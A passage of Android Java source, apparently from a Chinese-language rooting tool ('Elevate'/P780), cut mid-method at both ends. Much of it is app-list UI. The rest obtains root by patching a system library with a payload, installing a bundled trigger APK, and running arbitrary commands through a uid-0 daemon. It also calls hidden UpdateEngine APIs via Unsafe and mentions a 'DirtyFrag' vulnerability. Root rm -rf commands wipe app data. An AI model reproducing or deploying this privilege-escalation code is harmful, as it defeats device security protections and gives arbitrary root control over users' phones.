        public long getItemId(int position) {
            return position;
        }

        @Override
        public View getView(int position, View convertView, android.view.ViewGroup parent) {
            LinearLayout row = new LinearLayout(MainActivity.this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(android.view.Gravity.CENTER_VERTICAL);
            row.setPadding(dp(16), dp(8), dp(16), dp(8));

            ImageView icon = new ImageView(MainActivity.this);
            android.content.pm.PackageInfo pi = items.get(position);
            try {
                icon.setImageDrawable(pi.applicationInfo.loadIcon(getPackageManager()));
            } catch (Throwable ignored) {
            }
            row.addView(icon, new LinearLayout.LayoutParams(dp(40), dp(40)));

            LinearLayout texts = new LinearLayout(MainActivity.this);
            texts.setOrientation(LinearLayout.VERTICAL);
            texts.setPadding(dp(12), 0, dp(8), 0);
            TextView name = txt(labels.get(position), C_TEXT, 15, false);
            name.setSingleLine(true);
            name.setEllipsize(android.text.TextUtils.TruncateAt.END);
            TextView pkg = txt(pi.packageName, C_DIM, 11, false);
            pkg.setSingleLine(true);
            pkg.setEllipsize(android.text.TextUtils.TruncateAt.END);
            texts.addView(name);
            texts.addView(pkg);
            row.addView(texts, new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

            TextView arrow = txt("›", C_DIM, 20, false);
            row.addView(arrow);
            return row;
        }
    }

    private void pickApp(String title, PickCallback cb) {
        java.util.List<android.content.pm.PackageInfo> all;
        try {
            all = new java.util.ArrayList<>(getPackageManager().getInstalledPackages(0));
        } catch (Throwable t) {
            showText(title, "读取包列表失败: " + t);
            return;
        }
        all.sort((a, b) -> a.packageName.compareTo(b.packageName));

        final AppAdapter adapter = new AppAdapter();
        adapter.setAll(all);

        EditText search = new EditText(this);
        search.setHint("搜索应用名或包名");
        search.setSingleLine(true);
        search.setTextSize(13);
        search.setTextColor(C_TEXT);
        search.setHintTextColor(C_DIM);
        android.graphics.drawable.GradientDrawable bg =
                new android.graphics.drawable.GradientDrawable();
        bg.setColor(C_CARD2);
        bg.setCornerRadius(dp(12));
        search.setBackground(bg);
        search.setPadding(dp(12), dp(8), dp(12), dp(8));

        android.widget.ListView list = new android.widget.ListView(this);
        list.setAdapter(adapter);
        list.setDividerHeight(0);

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(16), dp(8), dp(16), dp(8));
        box.addView(search, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));
        LinearLayout.LayoutParams listLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(420));
        listLp.topMargin = dp(8);
        box.addView(list, listLp);

        final android.app.AlertDialog dlg = new android.app.AlertDialog.Builder(this)
                .setTitle(title)
                .setView(box)
                .setNegativeButton("取消", null)
                .create();
        search.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int a, int b, int c) {
            }

            public void onTextChanged(CharSequence s, int a, int b, int c) {
                adapter.filter(s.toString());
            }

            public void afterTextChanged(android.text.Editable s) {
            }
        });
        list.setOnItemClickListener((parent, view, position, id) -> {
            String pkg = ((android.content.pm.PackageInfo) adapter.getItem(position)).packageName;
            dlg.dismiss();
            cb.onPick(pkg);
        });
        dlg.show();
    }

    // ===================== apps page =====================
    private final java.util.LinkedHashMap<String, AppEntry> appMap =
            new java.util.LinkedHashMap<>();
    private java.util.List<AppEntry> appAll = new java.util.ArrayList<>();

    private static final class AppEntry {
        final String pkg;
        final String label;
        final boolean sys;
        AppEntry(String pkg, String label, boolean sys) {
            this.pkg = pkg;
            this.label = label;
            this.sys = sys;
        }
    }
    private final java.util.HashMap<String, String> appLabels = new java.util.HashMap<>();
    private final java.util.HashMap<String, Long> appSizes = new java.util.HashMap<>();
    private AppRowAdapter appRowAdapter;
    private android.widget.ListView appList;
    private EditText appSearch;
    private TextView chipAll, chipUser, chipSys, appsHint;
    private int appFilter = 0;
    private boolean appSizesLoading = false;

    private LinearLayout buildAppsPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setBackgroundColor(C_BG);
        page.setPadding(dp(20), dp(20), dp(20), dp(6));

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(android.view.Gravity.CENTER_VERTICAL);
        LinearLayout headText = new LinearLayout(this);
        headText.setOrientation(LinearLayout.VERTICAL);
        headText.addView(txt("应用", C_TEXT, 22, true));
        appsHint = txt("加载中…", C_DIM, 11, false);
        headText.addView(appsHint);
        head.addView(headText, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        Button refresh = smallButton("刷新");
        refresh.setOnClickListener(v -> {
            loadApps();
            loadAppSizes(true);
        });
        head.addView(refresh, new LinearLayout.LayoutParams(dp(58), dp(34)));
        page.addView(head);

        LinearLayout searchRow = new LinearLayout(this);
        searchRow.setOrientation(LinearLayout.HORIZONTAL);
        searchRow.setGravity(android.view.Gravity.CENTER_VERTICAL);
        appSearch = new EditText(this);
        appSearch.setHint("搜索应用名或包名");
        appSearch.setTextSize(13);
        appSearch.setTextColor(C_TEXT);
        appSearch.setHintTextColor(C_DIM);
        appSearch.setSingleLine(true);
        android.graphics.drawable.GradientDrawable sbg =
                new android.graphics.drawable.GradientDrawable();
        sbg.setColor(C_CARD);
        sbg.setCornerRadius(dp(12));
        appSearch.setBackground(sbg);
        appSearch.setPadding(dp(12), dp(8), dp(12), dp(8));
        searchRow.addView(appSearch, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        page.addView(searchRow, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));

        LinearLayout chips = new LinearLayout(this);
        chips.setOrientation(LinearLayout.HORIZONTAL);
        chipAll = filterChip("全部", 0);
        chipUser = filterChip("用户应用", 1);
        chipSys = filterChip("系统应用", 2);
        LinearLayout.LayoutParams cp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, dp(30));
        cp.rightMargin = dp(8);
        cp.topMargin = dp(8);
        chips.addView(chipAll, cp);
        chips.addView(chipUser, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, dp(30), 0));
        chips.addView(chipSys, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, dp(30), 0));
        page.addView(chips);

        appList = new android.widget.ListView(this);
        appList.setDividerHeight(0);
        appRowAdapter = new AppRowAdapter();
        appList.setAdapter(appRowAdapter);
        appList.setOnItemClickListener((parent, view, position, id) -> {
            AppEntry e = appRowAdapter.visible().get(position);
            showAppSheet(e.pkg);
        });
        page.addView(appList, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        appSearch.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int a, int b, int c) {
            }

            public void onTextChanged(CharSequence s, int a, int b, int c) {
                appRowAdapter.notifyDataSetChanged();
            }

            public void afterTextChanged(android.text.Editable s) {
            }
        });
        loadApps();
        return page;
    }

    private TextView filterChip(String label, int mode) {
        TextView t = txt(label, C_DIM, 11, false);
        t.setPadding(dp(12), dp(5), dp(12), dp(5));
        t.setOnClickListener(v -> {
            appFilter = mode;
            updateFilterChips();
            appRowAdapter.notifyDataSetChanged();
        });
        return t;
    }

    private void updateFilterChips() {
        TextView[] cs = {chipAll, chipUser, chipSys};
        for (int i = 0; i < cs.length; i++) {
            if (cs[i] == null) {
                continue;
            }
            boolean on = i == appFilter;
            cs[i].setTextColor(on ? C_ACCENT : C_DIM);
            android.graphics.drawable.GradientDrawable bg =
                    new android.graphics.drawable.GradientDrawable();
            bg.setColor(on ? C_CARD2 : 0x00000000);
            bg.setCornerRadius(dp(10));
            cs[i].setBackground(bg);
        }
    }

    private void loadApps() {
        new Thread(() -> {
            java.util.LinkedHashMap<String, AppEntry> map = new java.util.LinkedHashMap<>();
            java.util.List<android.content.pm.PackageInfo> vis = new java.util.ArrayList<>();
            try {
                vis.addAll(getPackageManager().getInstalledPackages(0));
            } catch (Throwable ignored) {
            }
            for (android.content.pm.PackageInfo pi : vis) {
                String lbl;
                try {
                    lbl = String.valueOf(pi.applicationInfo.loadLabel(getPackageManager()));
                } catch (Throwable t) {
                    lbl = pi.packageName;
                }
                boolean sys = (pi.applicationInfo.flags
                        & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0;
                map.put(pi.packageName, new AppEntry(pi.packageName, lbl, sys));
            }
            if (daemonAlive()) {
                String out = rootExec("ls /data/data", 20000);
                for (String line : out.split("\n")) {
                    String pkg = line.trim();
                    if (pkg.isEmpty() || pkg.contains(" ")) {
                        continue;
                    }
                    if (!map.containsKey(pkg)) {
                        map.put(pkg, new AppEntry(pkg, pkg, false));
                    }
                }
            }
            java.util.List<AppEntry> all = new java.util.ArrayList<>(map.values());
            all.sort((a, b) -> a.label.compareToIgnoreCase(b.label));
            ui.post(() -> {
                appMap.clear();
                appMap.putAll(map);
                appAll = all;
                updateFilterChips();
                appRowAdapter.notifyDataSetChanged();
                appsHint.setText(all.size() + " 个应用 · 数据大小由 uid0 扫描");
                loadAppSizes(false);
            });
        }, "p780-apps").start();
    }

    private void loadAppSizes(boolean force) {
        if (appSizesLoading) {
            return;
        }
        if (!force && !appSizes.isEmpty()) {
            appRowAdapter.notifyDataSetChanged();
            return;
        }
        if (!daemonAlive()) {
            if (appsHint != null) {
                appsHint.setText("未连接：请先在首页获取 Root");
            }
            return;
        }
        appSizesLoading = true;
        new Thread(() -> {
            String out = rootExec("du -sk /data/data/* 2>/dev/null", 120000);
            final java.util.HashMap<String, Long> map = new java.util.HashMap<>();
            for (String line : out.split("\n")) {
                String s = line.trim();
                int tab = s.indexOf('\t');
                if (tab <= 0) {
                    continue;
                }
                try {
                    long kb = Long.parseLong(s.substring(0, tab).trim());
                    String path = s.substring(tab + 1).trim();
                    int slash = path.lastIndexOf('/');
                    if (slash > 0) {
                        map.put(path.substring(slash + 1), kb);
                    }
                } catch (Throwable ignored) {
                }
            }
            ui.post(() -> {
                appSizes.clear();
                appSizes.putAll(map);
                appSizesLoading = false;
                appRowAdapter.notifyDataSetChanged();
                if (appsHint != null) {
                    appsHint.setText(appAll.size() + " 个应用 · 已统计 "
                            + map.size() + " 个数据目录");
                }
            });
        }, "p780-app-sizes").start();
    }

    private String fmtSize(long kb) {
        if (kb < 1024) {
            return kb + " KB";
        }
        double mb = kb / 1024.0;
        if (mb < 100) {
            return String.format(java.util.Locale.US, "%.1f MB", mb);
        }
        return Math.round(mb) + " MB";
    }

    private boolean matchesFilter(AppEntry e) {
        if (appFilter == 1 && e.sys) {
            return false;
        }
        if (appFilter == 2 && !e.sys) {
            return false;
        }
        String q = appSearch == null ? "" : appSearch.getText().toString().trim().toLowerCase();
        if (q.isEmpty()) {
            return true;
        }
        return e.label.toLowerCase().contains(q) || e.pkg.toLowerCase().contains(q);
    }

    private final class AppRowAdapter extends android.widget.BaseAdapter {
        java.util.List<AppEntry> visible() {
            java.util.List<AppEntry> out = new java.util.ArrayList<>();
            for (AppEntry e : appAll) {
                if (matchesFilter(e)) {
                    out.add(e);
                }
            }
            return out;
        }

        @Override
        public int getCount() {
            return visible().size();
        }

        @Override
        public Object getItem(int position) {
            return visible().get(position);
        }

        @Override
        public long getItemId(int position) {
            return position;
        }

        @Override
        public View getView(int position, View convertView, android.view.ViewGroup parent) {
            AppEntry e = visible().get(position);
            LinearLayout row = new LinearLayout(MainActivity.this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(android.view.Gravity.CENTER_VERTICAL);
            row.setPadding(dp(4), dp(8), dp(4), dp(8));

            ImageView icon = new ImageView(MainActivity.this);
            try {
                icon.setImageDrawable(getPackageManager().getApplicationIcon(e.pkg));
            } catch (Throwable ignored) {
            }
            row.addView(icon, new LinearLayout.LayoutParams(dp(40), dp(40)));

            LinearLayout texts = new LinearLayout(MainActivity.this);
            texts.setOrientation(LinearLayout.VERTICAL);
            texts.setPadding(dp(12), 0, dp(8), 0);
            TextView name = txt(e.label, C_TEXT, 15, false);
            name.setSingleLine(true);
            name.setEllipsize(android.text.TextUtils.TruncateAt.END);
            Long kb = appSizes.get(e.pkg);
            String size = kb == null ? "—" : fmtSize(kb);
            TextView sub = txt(e.pkg + "  ·  " + size, C_DIM, 11, false);
            sub.setSingleLine(true);
            sub.setEllipsize(android.text.TextUtils.TruncateAt.END);
            texts.addView(name);
            texts.addView(sub);
            row.addView(texts, new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

            TextView tag = txt(e.sys ? "系统" : "用户",
                    e.sys ? 0xFF8A94A6 : C_ACCENT, 10, false);
            row.addView(tag);
            return row;
        }
    }

    private void showAppSheet(String pkg) {
        android.content.pm.PackageInfo pi = null;
        try {
            pi = getPackageManager().getPackageInfo(pkg, 0);
        } catch (Throwable ignored) {
        }
        String lbl = appLabels.containsKey(pkg) ? appLabels.get(pkg) : pkg;
        boolean sys = pi != null && (pi.applicationInfo.flags
                & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0;
        Long kb = appSizes.get(pkg);
        StringBuilder info = new StringBuilder();
        info.append("包名  ").append(pkg).append('\n');
        if (pi != null) {
            info.append("版本  ").append(pi.versionName).append(" (").append(pi.versionCode)
                    .append(")\n");
            info.append("目标  SDK ").append(pi.applicationInfo.targetSdkVersion).append('\n');
            info.append("类型  ").append(sys ? "系统应用" : "用户应用").append('\n');
            try {
                info.append("路径  ").append(pi.applicationInfo.sourceDir).append('\n');
            } catch (Throwable ignored) {
            }
        }
        info.append("数据  ").append(kb == null ? "未统计" : fmtSize(kb));

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(20), dp(8), dp(20), dp(8));

        TextView tv = txt(info.toString(), C_DIM, 11, false);
        tv.setTypeface(android.graphics.Typeface.MONOSPACE);
        tv.setTextIsSelectable(true);
        box.addView(tv);

        box.addView(sheetButton("打开应用", () -> {
            try {
                android.content.Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
                if (i == null) {
                    android.widget.Toast.makeText(this, "没有启动入口",
                            android.widget.Toast.LENGTH_SHORT).show();
                } else {
                    startActivity(i);
                }
            } catch (Throwable t) {
                android.widget.Toast.makeText(this, String.valueOf(t),
                        android.widget.Toast.LENGTH_SHORT).show();
            }
        }));
        box.addView(sheetButton("应用信息（系统设置）", () -> {
            try {
                android.content.Intent i = new android.content.Intent(
                        android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                        android.net.Uri.parse("package:" + pkg));
                i.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            } catch (Throwable t) {
                android.widget.Toast.makeText(this, String.valueOf(t),
                        android.widget.Toast.LENGTH_SHORT).show();
            }
        }));
        box.addView(sheetButton("卸载（系统界面）", () -> {
            try {
                android.content.Intent i = new android.content.Intent(
                        android.content.Intent.ACTION_DELETE,
                        android.net.Uri.parse("package:" + pkg));
                i.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            } catch (Throwable t) {
                android.widget.Toast.makeText(this, String.valueOf(t),
                        android.widget.Toast.LENGTH_SHORT).show();
            }
        }));
        box.addView(sheetButton("清理缓存", () -> {
            new Thread(() -> {
                String out = rootExec("rm -rf /data/data/" + pkg + "/cache/* "
                        + "/data/data/" + pkg + "/code_cache/* 2>/dev/null; "
                        + "du -sm /data/data/" + pkg + " 2>/dev/null", 20000);
                ui.post(() -> {
                    android.widget.Toast.makeText(this, "已清理缓存 " + out,
                            android.widget.Toast.LENGTH_SHORT).show();
                    loadAppSizes(true);
                });
            }).start();
        }));
        box.addView(sheetButton("清理全部数据（危险）", () -> new android.app.AlertDialog.Builder(this)
                .setTitle("清理 " + lbl)
                .setMessage("将删除 /data/data/" + pkg + " 下的全部文件，"
                        + "应用会回到首次启动状态，登录信息会丢失。")
                .setNegativeButton("取消", null)
                .setPositiveButton("确定清理", (d, w) -> new Thread(() -> {
                    String out = rootExec("rm -rf /data/data/" + pkg + "/* 2>/dev/null; "
                            + "du -sm /data/data/" + pkg + " 2>/dev/null", 30000);
                    ui.post(() -> {
                        android.widget.Toast.makeText(this, "已清理数据 " + out,
                                android.widget.Toast.LENGTH_SHORT).show();
                        loadAppSizes(true);
                    });
                }).start())
                .show()));

        ScrollView sv = new ScrollView(this);
        sv.addView(box);
        new android.app.AlertDialog.Builder(this)
                .setTitle(lbl)
                .setView(sv)
                .setNegativeButton("关闭", null)
                .show();
    }

    private Button sheetButton(String label, Runnable r) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextSize(13);
        b.setTextColor(C_TEXT);
        android.graphics.drawable.GradientDrawable bg =
                new android.graphics.drawable.GradientDrawable();
        bg.setColor(C_CARD2);
        bg.setCornerRadius(dp(12));
        b.setBackground(bg);
        b.setOnClickListener(v -> r.run());
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(44));
        lp.topMargin = dp(8);
        b.setLayoutParams(lp);
        return b;
    }

    private String readText(String path) {
        try {
            byte[] all = java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(path));
            return new String(all, java.nio.charset.StandardCharsets.UTF_8);
        } catch (Exception e) {
            return null;
        }
    }

    private void writeText(String path, String text) {
        try (java.io.FileOutputStream out = new java.io.FileOutputStream(path)) {
            out.write(text.getBytes(java.nio.charset.StandardCharsets.UTF_8));
        } catch (Exception ignored) {
        }
    }

    private void refreshStatus() {
        boolean ready = daemonAlive() || (termThread != null && termThread.isAlive());
        if (statusView != null) {
            statusView.setText(ready ? "\u5df2\u8fde\u63a5 \u00b7 uid 0" : "\u672a\u8fde\u63a5");
            if (hintView != null) {
                hintView.setText(ready ? "\u53ef\u5728\u300c\u7ec8\u7aef\u300d\u9875\u6267\u884c\u547d\u4ee4"
                        : (libraryPatched() ? "\u5df2\u5c31\u7eea\uff0c\u8bf7\u5b8c\u6210\u5b89\u88c5\u786e\u8ba4"
                        : "\u70b9\u4e0b\u65b9\u6309\u94ae\u83b7\u53d6"));
            }
            statusView.setTextColor(0xFFEDEFF2);
            View d = findViewById(android.R.id.icon1);
            if (d != null && d.getBackground() instanceof android.graphics.drawable.GradientDrawable) {
                ((android.graphics.drawable.GradientDrawable) d.getBackground())
                        .setColor(ready ? 0xFF2DD4BF : 0xFF8A94A6);
            }
        }
        if (rootButton != null) {
            rootButton.setText(ready ? "\u91cd\u65b0\u83b7\u53d6" : "\u83b7\u53d6 Root");
        }
    }

    private void cleanupState() {
        if (daemonAlive()) {
            writeText(daemonCmd, "__quit\n");
            seq++;
            writeText(daemonSeq, String.valueOf(seq) + "\n");
            try {
                Thread.sleep(1200);
            } catch (InterruptedException ignored) {
            }
        }
        for (String n : new String[]{"p780_state", "p780_beat", "p780_cmd", "p780_seq", "p780_out"}) {
            new java.io.File(getFilesDir(), n).delete();
        }
        if (!daemonAlive()) {
            new java.io.File(getFilesDir(), "p780_lock").delete();
        }
    }

    private boolean libraryPatched() {
        try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(PatchData.LIB, "r")) {
            raf.seek(PatchData.SENTRY);
            byte[] entry = new byte[16];
            raf.readFully(entry);
            return !hex(entry).equals(PatchData.PROLOGUE_HEX);
        } catch (Throwable t) {
            return false;
        }
    }

    private void log(String line) {
        android.util.Log.i("Elevate", line);
        ui.post(() -> {
            consoleView.append(line.endsWith("\n") ? line : line + "\n");
            if (scrollView != null) {
                scrollView.post(() -> scrollView.fullScroll(View.FOCUS_DOWN));
            }
        });
    }

    private void requestRoot() {
        if (!daemonAlive()) {
            new java.io.File(getFilesDir(), "p780_lock").delete();
        }
        rootButton.setEnabled(false);
        statusView.setText("\u6b63\u5728\u5199\u5165\u8f7d\u8377\u2026");
        new Thread(() -> {
            String report = patchProbe();
            int ok = 0, bad = 0;
            for (String line : report.split("\n")) {
                if (line.contains("block 0x") && line.contains(": OK")) ok++;
                else if (line.contains("MISMATCH") || line.contains("ABORT:")) bad++;
            }
            log("\u5199\u5165\u8f7d\u8377\uff1a" + ok + " \u5757\u6210\u529f\uff0c" + bad + " \u5757\u5f02\u5e38");
            if (bad > 0) log(report);
            if (daemonAlive()) {
                ui.post(() -> {
                    rootButton.setEnabled(true);
                    refreshStatus();
                });
                return;
            }
            ui.post(() -> {
                statusView.setText("\u9700\u8981\u4e00\u6b21\u5b89\u88c5\u786e\u8ba4");
                rootButton.setEnabled(true);
                showTriggerHint();
            });
        }).start();
    }

    private void showTriggerHint() {
        installTrigger();
    }

    private void installTrigger() {
        new Thread(() -> {
            try {
                java.io.File apk = new java.io.File(getCacheDir(), ApkProvider.NAME);
                try (java.io.InputStream in = getAssets().open("trigger.apk");
                     java.io.FileOutputStream out = new java.io.FileOutputStream(apk)) {
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = in.read(buf)) > 0) {
                        out.write(buf, 0, n);
                    }
                }
                android.net.Uri uri = android.net.Uri.parse(
                        "content://" + ApkProvider.AUTHORITY + "/" + ApkProvider.NAME);
                android.content.Intent intent = new android.content.Intent(
                        android.content.Intent.ACTION_INSTALL_PACKAGE);
                intent.setData(uri);
                intent.addFlags(android.content.Intent.FLAG_GRANT_READ_URI_PERMISSION);
                ui.post(() -> {
                    startActivity(intent);
                    log("\u5df2\u6253\u5f00\u7cfb\u7edf\u5b89\u88c5\u5668\uff0c\u8bf7\u70b9\u300c\u5b89\u88c5\u300d\u3002");
                });
            } catch (Throwable t) {
                log("\u89e6\u53d1\u5b89\u88c5\u5931\u8d25: " + t);
            }
        }).start();
    }

    private void runCommand() {
        String cmd = commandInput.getText().toString().trim();
        if (cmd.isEmpty()) {
            return;
        }
        history.add(cmd);
        historyPos = history.size();
        commandInput.setText("");
        hideKeyboard();
        if (!daemonAlive()) {
            log("\u672a\u8fde\u63a5\uff1a\u8bf7\u5148\u70b9\u300c\u83b7\u53d6 Root\u300d\u5e76\u5b8c\u6210\u4e00\u6b21\u5b89\u88c5\u3002");
            refreshStatus();
            return;
        }
        runButton.setEnabled(false);
        new Thread(() -> {
            writeText(daemonCmd, cmd + "\n");
            seq++;
            writeText(daemonSeq, String.valueOf(seq) + "\n");
            String out = null;
            for (int i = 0; i < 40; i++) {
                try {
                    Thread.sleep(150);
                } catch (InterruptedException ignored) {
                }
                String text = readText(daemonOut);
                if (text != null && text.contains("SEQ " + seq + " END")) {
                    out = text;
                    break;
                }
            }
            final String result = out;
            ui.post(() -> {
                runButton.setEnabled(true);
                log("$ " + cmd);
                log(result == null ? "(\u8d85\u65f6)" : result.replace("SEQ " + seq + " END", "").trim());
            });
        }).start();
    }

    private void runHeadless(String what) {
        switch (what) {
            case "patch": execute(Probe.PATCH); break;
            case "unpatch": execute(Probe.UNPATCH); break;
            case "ue": startUpdateEngineProbe(); break;
            case "check": execute(Probe.CHECK); break;
            default: execute(Probe.CHECK); break;
        }
    }

    /** Drive android.os.UpdateEngineService via reflection (hidden API). */
    private void startUpdateEngineProbe() {
        final StringBuilder sb = new StringBuilder("UE PROBE\n");
        try {
            final Class<?> ueCls = Class.forName("android.os.UpdateEngine");
            final Class<?> cbCls = Class.forName("android.os.UpdateEngineCallback");
            final Object ue = ueCls.getDeclaredConstructor().newInstance();
            Class<?> unsafeCls = Class.forName("sun.misc.Unsafe");
            java.lang.reflect.Field uf = unsafeCls.getDeclaredField("theUnsafe");
            uf.setAccessible(true);
            Object unsafe = uf.get(null);
            Object cb = unsafeCls.getMethod("allocateInstance", Class.class).invoke(unsafe, cbCls);
            ueCls.getMethod("bind", cbCls).invoke(ue, cb);
            sb.append("bind called\n");
            ui.postDelayed(() -> {
                try { ueCls.getMethod("cancel").invoke(ue); sb.append("cancel OK\n"); }
                catch (Throwable t) { sb.append("cancel ERR ").append(t).append('\n'); }
                ui.postDelayed(() -> {
                    try { ueCls.getMethod("unbind").invoke(ue); } catch (Throwable ignored) { }
                    log(sb.toString());
                    android.util.Log.i("Elevate", sb.toString());
                }, 800);
            }, 1200);
        } catch (Throwable t) {
            sb.append("ERR ").append(t).append('\n');
            log(sb.toString());
            android.util.Log.i("Elevate", sb.toString());
        }
    }
    private enum Probe {
        READ_ONLY,
        RESOURCES,
        LOOPBACK,
        FILEBACKED_UDP,
        ESP_PAGE_WRITE,
        SYS_WRITE,
        STUB_TEST,
        PATCH,
        UNPATCH,
        CHECK
    }

    private void execute(Probe probe) {
        setProbeButtonsEnabled(false);
        outputView.setText("检查中……");
        new Thread(() -> {
            String result;
            try {
                if (probe == Probe.RESOURCES) {
                    result = resourceProbe();
                } else if (probe == Probe.LOOPBACK) {
                    result = loopbackProbe();
                } else if (probe == Probe.FILEBACKED_UDP) {
                    result = fileBackedUdpProbe();
                } else if (probe == Probe.ESP_PAGE_WRITE) {
                    result = espPageCacheProbe();
                } else if (probe == Probe.SYS_WRITE) {
                    result = sysWriteProbe();
                } else if (probe == Probe.CHECK) {
                    result = checkProbe();
                } else if (probe == Probe.PATCH) {
                    result = patchProbe();
                } else if (probe == Probe.UNPATCH) {
                    result = unpatchProbe();
                } else if (probe == Probe.STUB_TEST) {
                    result = readOnlyProbe() + "\n\n"
                            + runStubSelfTest();
                } else {
                    result = readOnlyProbe();
                }
            } catch (Exception e) {
                result = "Unexpected probe error: " + describe(e);
            }
            final String complete = result;
            publishReport(complete);
            runOnUiThread(() -> {
                outputView.setText(complete);
                setProbeButtonsEnabled(true);
            });
        }, "p780-ipsec-diagnostics").start();
    }

    private void setProbeButtonsEnabled(boolean enabled) {
    }

    private String readOnlyProbe() {
        StringBuilder report = new StringBuilder();
        report.append("P780 IPsec / UDP diagnostics 0.4.0\n");
        report.append("Android API: ").append(Build.VERSION.SDK_INT).append('\n');
        report.append("Device model: ").append(Build.MODEL).append('\n');
        report.append("Kernel version: ")
                .append(System.getProperty("os.version", "unavailable")).append('\n');
        report.append("IPsec service: ");
        try {
            report.append(getSystemService(IpSecManager.class) != null
                    ? "manager accessible" : "manager unavailable");
        } catch (Exception e) {
            report.append("lookup failed: ").append(describe(e));
        }
        report.append("\nNO resource allocation; NO traffic during this check.\n");
        report.append("Does NOT establish DirtyFrag vulnerability or root access.");
        return report.toString();
    }

    private String resourceProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nRESOURCE PROBE (user-initiated)\n");
        if (Build.VERSION.SDK_INT < 28) {
            report.append("SKIPPED: IPsec public API requires Android API 28+");
            return report.toString();
        }

        IpSecManager manager = getSystemService(IpSecManager.class);
        if (manager == null) {
            report.append("SKIPPED: IpSecManager unavailable");
            return report.toString();
        }

        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket udp = null;
        IpSecTransform transform = null;
        byte[] encryptionKey = new byte[16];
        byte[] authenticationKey = new byte[32];

        try {
            // TEST-NET-2 (RFC 5737); an address only, never contacted.
            InetAddress remote = InetAddress.getByAddress(TEST_REMOTE);
            InetAddress local = InetAddress.getByAddress(TEST_LOCAL);

            report.append("1. Reserve SPI (198.51.100.1): ");
            try {
                spi = manager.allocateSecurityParameterIndex(remote);
                report.append("PASS; SPI allocated\n");
            } catch (Exception e) {
                report.append("FAIL: ").append(describe(e)).append('\n');
                return report.toString();
            }

            report.append("2. Open UDP encapsulation socket: ");
            try {
                udp = manager.openUdpEncapsulationSocket();
                report.append("PASS; bound local port ")
                        .append(udp.getPort()).append("; no traffic\n");
            } catch (Exception e) {
                report.append("FAIL: ").append(describe(e)).append('\n');
                return report.toString();
            }

            report.append("3. Create unassigned transport transform: ");
            try {
                SecureRandom random = new SecureRandom();
                random.nextBytes(encryptionKey);
                random.nextBytes(authenticationKey);

                IpSecAlgorithm encryption = new IpSecAlgorithm(
                        IpSecAlgorithm.CRYPT_AES_CBC, encryptionKey);
                IpSecAlgorithm authentication = new IpSecAlgorithm(
                        IpSecAlgorithm.AUTH_HMAC_SHA256, authenticationKey, 128);

                // No applyTransportModeTransform call; no send or receive.
                transform = new IpSecTransform.Builder(this)
                        .setEncryption(encryption)
                        .setAuthentication(authentication)
                        .setIpv4Encapsulation(udp, 4500)
                        .buildTransportModeTransform(local, spi);
                report.append("PASS; installed temporarily, NEVER applied\n");
            } catch (Exception e) {
                report.append("FAIL: ").append(describe(e)).append('\n');
            }
        } catch (Exception e) {
            report.append("Setup failed: ").append(describe(e)).append('\n');
        } finally {
            if (transform != null) {
                try {
                    transform.close();
                    report.append("Transform closed.\n");
                } catch (Exception e) {
                    report.append("Transform close failed: ").append(describe(e)).append('\n');
                }
            }
            if (udp != null) {
                try {
                    udp.close();
                    report.append("UDP socket closed.\n");
                } catch (Exception e) {
                    report.append("UDP socket close failed: ").append(describe(e)).append('\n');
                }
            }
            if (spi != null) {
                try {
                    spi.close();
                    report.append("SPI allocation closed.\n");
                } catch (Exception e) {
                    report.append("SPI close failed: ").append(describe(e)).append('\n');
                }
            }
            Arrays.fill(encryptionKey, (byte) 0);
            Arrays.fill(authenticationKey, (byte) 0);
        }

        report.append("No packets sent; no sockets assigned; no exploit attempted.\n");
        report.append("PASS indicates public API resource support only, NOT DirtyFrag.");
        return report.toString();
    }

    private String loopbackProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nUDP/ESP LOOPBACK DIAGNOSTIC (user-initiated)\n");
        report.append("Scope: 127.0.0.1 only; one plain UDP datagram and one API-protected datagram.\n");
        if (Build.VERSION.SDK_INT < 28) {
